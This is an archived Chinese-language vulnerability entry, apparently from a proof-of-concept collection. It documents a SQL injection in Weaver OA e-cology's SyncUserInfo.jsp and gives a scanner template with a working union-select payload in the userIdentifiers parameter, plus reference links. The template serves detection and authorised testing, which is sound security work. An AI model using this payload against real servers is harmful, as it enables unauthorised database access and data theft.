---
title: 'e-cology-syncuserinfo-sqli: 泛微OA e-cology syncuserinfo SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA e-cology syncuserinfo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-syncuserinfo-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vzZkKKUgrbI8c_MYrhzCRZxZG2WVu3V_5H7YKE_yBhlyNruww49ZncCnn27tQ1elN6hcgTAoCKeGN2vILzK7SFlWezjxJ0OkuU46j_BYTfHgGgWlbA
references:
- https://qkl.seebug.org/vuldb/ssvid-99405
- https://github.com/chaitin/xray/blob/master/pocs/ecology-syncuserinfo-sqli.yml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-syncuserinfo-sqli.yaml
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://s4e.io/tools/weaver-ecology-syncuserinfo-sql-injection-scanner
- https://avd.aliyun.com/product?prod=e-cology
---

# e-cology-syncuserinfo-sqli: 泛微OA e-cology syncuserinfo SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vzZkKKUgrbI8c_MYrhzCRZxZG2WVu3V_5H7YKE_yBhlyNruww49ZncCnn27tQ1elN6hcgTAoCKeGN2vILzK7SFlWezjxJ0OkuU46j_BYTfHgGgWlbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA e-cology syncuserinfo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA e-cology syncuserinfo SQL注入漏洞 app="Weaver-OA"

## PoC

```yaml
id: e-cology-syncuserinfo-sqli

info:
  name: 泛微OA e-cology syncuserinfo SQL注入漏洞
  author: MaxSecurity
  severity: critical
  description: |-
    泛微OA e-cology syncuserinfo SQL注入漏洞 app="Weaver-OA"
  reference:
    - https://www.weaver.com.cn/
  tags: ecology,sqli
  created: 2023/06/23

set:
  r1: randomInt(40000, 44800)
  r2: randomInt(40000, 44800)
rules:
  r0:
    request:
      method: GET
      path: /mobile/plugin/SyncUserInfo.jsp?userIdentifiers=-1)union(select(3),null,null,null,null,null,str({{r1}}*{{r2}}),null
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-syncuserinfo-sqli-泛微oa-e-cology-syncuserinfo-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-syncuserinfo-sqli-泛微oa-e-cology-syncuserinfo-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-syncuserinfo-sqli.yaml
- https://qkl.seebug.org/vuldb/ssvid-99405
- https://github.com/chaitin/xray/blob/master/pocs/ecology-syncuserinfo-sqli.yml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-syncuserinfo-sqli.yaml
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://s4e.io/tools/weaver-ecology-syncuserinfo-sql-injection-scanner
- https://avd.aliyun.com/product?prod=e-cology
